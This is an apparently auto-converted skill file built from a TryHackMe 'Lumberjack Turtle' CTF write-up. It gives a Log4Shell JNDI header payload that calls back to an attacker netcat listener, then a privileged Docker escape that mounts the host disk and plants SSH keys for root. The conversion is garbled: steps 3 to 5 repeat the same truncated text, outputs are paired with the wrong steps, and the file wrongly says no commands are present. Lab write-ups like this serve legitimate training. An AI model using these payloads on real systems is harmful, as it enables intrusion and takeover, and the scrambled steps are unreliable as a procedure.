---
id: challenge-lumberjack-turtle-a40dda
name: Lumberjack Turtle
description: Welcome to my another writeup! In this TryHackMe Lumberjack Turtle room, you'll learn: Log4Shell, docker container escape! Without further ado, let's dive in.
category: web
triggers: [lumberjack turtle, path_traversal, tryhackme, lumberjack, turtle]
tools: [gobuster, feroxbuster, dirb, curl, wget, netcat, socat, python, file, docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-7777c29b128a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Lumberjack Turtle

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-7777c29b128a.json` (`TECH-165D26217CFBB16C`)
**Source validation:** `imported`

## When to use

- Lumberjack Turtle
- path_traversal
- TryHackMe

## Steps

### 1. Background

No logs, no crime... so says the lumberjack. Difficulty: Medium Overall difficulty for me: Easy Initial foothold: Easy Privilege escalation: Very easy

**Expected:** What do lumberjacks and turtles have to do with this challenge? Hack into the machine. Get root. You'll figure it out.

### 2. HTTP on Port 80

Let's take a look at the home page! Let's enumerate hidden directory via gobuster! Found directory: /~logs! Hmm... Let's use feroxbuster to go deeper: Found directory: /log4j! /~logs/log4j: Since the directory indicates us about Log4Shell, or log4j remote code execution vulnerability in 2021, I'll use a payload to test it: There are many articles and blogs talking about Log4Shell RCE exploit: Log4Shell: RCE 0-day exploit found in log4j, a popular Java logging package CVE-2021-44228 – Log4j 2 Vul Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# nc -lnvp 1337 listening on [any] 1337 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# curl -H 'X-Api-Version: ${jndi:ldap://{target_ip}:1337/}' http://$RHOSTS/~logs/log4j ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# nc -lnvp 1337 listening on [any] 1337 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 45476 0 `�

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# curl http://$RHOSTS/ What you doing here? There is nothing for you to C. Grab a cup of java and look deeper. ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# gobuster dir -u http://$RHOSTS/ -w /usr/share/wordlists/dirb/common.txt [...] /~logs (Status: 200) [Size: 29] /error (Status: 500) [Size: 73] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# curl http://$RHOSTS/~logs No logs, no crime. Go deeper. ... ┌──(root🌸siunam)

### 3. Docker root to host root

In the ip a command, it reveals that we're inside a docker container ({target_ip}): To escape this docker container, I'll: Check host disk via fdisk: In a well configured docker containers won't allow command like fdisk -l. However on miss-configured docker command where the flag --privileged or --device=/dev/sda1 with caps is specified, it is possible to get the privileges to see the host drive. (Source: HackTricks) Armed with this information, we can just mount the host drive (/dev/xvda1) to /m Documented artifact: bash-4.4# ip a 1: lo: mtu 65536 qdisc noqueue state UNKNOWN qlen 1000 link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00 inet 127.0.0.1/8 scope host lo valid_lft forever preferred_lft forever 4: eth0@if5: mtu 1500 qdisc noqueue state UP link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff inet {target_ip}/16 brd {target_ip} scope global eth0 valid_lft forever preferred_lft forever

**Expected:** bash-4.4# mkdir /mnt/mount bash-4.4# mount /dev/xvda1 /mnt/mount/ bash-4.4# ls -lah /mnt/mount/root/ total 28 drwx------ 4 root root 4.0K Dec 13 2021 . drwxr-xr-x 22 root root 4.0K Sep 28 02:52 .. drwxr-xr-x 2 root root 4.0K Dec 13 2021 ... -rw-r--r-- 1 root root 3.0K Apr 9 2018 .bashrc -rw-r--r-- 1 root root 148 Aug 17 2015 .profile drwx------ 2 root root 4.0K Dec 13 2021 .ssh -r-------- 1 root root 29 Dec 13 2021 root.txt ... ┌──(root🌸siunam)-[~/…/thm/ctf/Lumberjack-Turtle/.ssh] └─# ssh -i id_

### 4. Docker root to host root (command 2)

In the ip a command, it reveals that we're inside a docker container ({target_ip}): To escape this docker container, I'll: Check host disk via fdisk: In a well configured docker containers won't allow command like fdisk -l. However on miss-configured docker command where the flag --privileged or --device=/dev/sda1 with caps is specified, it is possible to get the privileges to see the host drive. (Source: HackTricks) Armed with this information, we can just mount the host drive (/dev/xvda1) to /m Documented artifact: bash-4.4# fdisk -l Disk /dev/xvda: 40 GiB, 42949672960 bytes, 83886080 sectors Units: sectors of 1 * 512 = 512 bytes Sector size (logical/physical): 512 bytes / 512 bytes I/O size (minimum/optimal): 512 bytes / 512 bytes Disklabel type: dos Disk identifier: 0x3650a2cc Device Boot Start End Sectors Size Id Type /dev/xvda1 * 2048 83886046 83883999 40G 83 Linux Disk /dev/xvdh: 1 GiB, 1073741824 bytes, 2097152 sectors Units: sectors of 1 * 512 = 512 bytes Sector size (logical/

**Expected:** bash-4.4# mkdir /mnt/mount bash-4.4# mount /dev/xvda1 /mnt/mount/ bash-4.4# ls -lah /mnt/mount/root/ total 28 drwx------ 4 root root 4.0K Dec 13 2021 . drwxr-xr-x 22 root root 4.0K Sep 28 02:52 .. drwxr-xr-x 2 root root 4.0K Dec 13 2021 ... -rw-r--r-- 1 root root 3.0K Apr 9 2018 .bashrc -rw-r--r-- 1 root root 148 Aug 17 2015 .profile drwx------ 2 root root 4.0K Dec 13 2021 .ssh -r-------- 1 root root 29 Dec 13 2021 root.txt ... ┌──(root🌸siunam)-[~/…/thm/ctf/Lumberjack-Turtle/.ssh] └─# ssh -i id_

### 5. Docker root to host root (command 3)

In the ip a command, it reveals that we're inside a docker container ({target_ip}): To escape this docker container, I'll: Check host disk via fdisk: In a well configured docker containers won't allow command like fdisk -l. However on miss-configured docker command where the flag --privileged or --device=/dev/sda1 with caps is specified, it is possible to get the privileges to see the host drive. (Source: HackTricks) Armed with this information, we can just mount the host drive (/dev/xvda1) to /m Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Lumberjack-Turtle] └─# mkdir .ssh;cd .ssh/ ┌──(root🌸siunam)-[~/…/thm/ctf/Lumberjack-Turtle/.ssh] └─# ssh-keygen Generating public/private rsa key pair. Enter file in which to save the key (/root/.ssh/id_rsa): /root/ctf/thm/ctf/Lumberjack-Turtle/.ssh/id_rsa Enter passphrase (empty for no passphrase): Enter same passphrase again: ┌──(root🌸siunam)-[~/…/thm/ctf/Lumberjack-Turtle/.ssh] └─# cat id_rsa.pub ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCTZ1

**Expected:** bash-4.4# mkdir /mnt/mount bash-4.4# mount /dev/xvda1 /mnt/mount/ bash-4.4# ls -lah /mnt/mount/root/ total 28 drwx------ 4 root root 4.0K Dec 13 2021 . drwxr-xr-x 22 root root 4.0K Sep 28 02:52 .. drwxr-xr-x 2 root root 4.0K Dec 13 2021 ... -rw-r--r-- 1 root root 3.0K Apr 9 2018 .bashrc -rw-r--r-- 1 root root 148 Aug 17 2015 .profile drwx------ 2 root root 4.0K Dec 13 2021 .ssh -r-------- 1 root root 29 Dec 13 2021 root.txt ... ┌──(root🌸siunam)-[~/…/thm/ctf/Lumberjack-Turtle/.ssh] └─# ssh -i id_

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
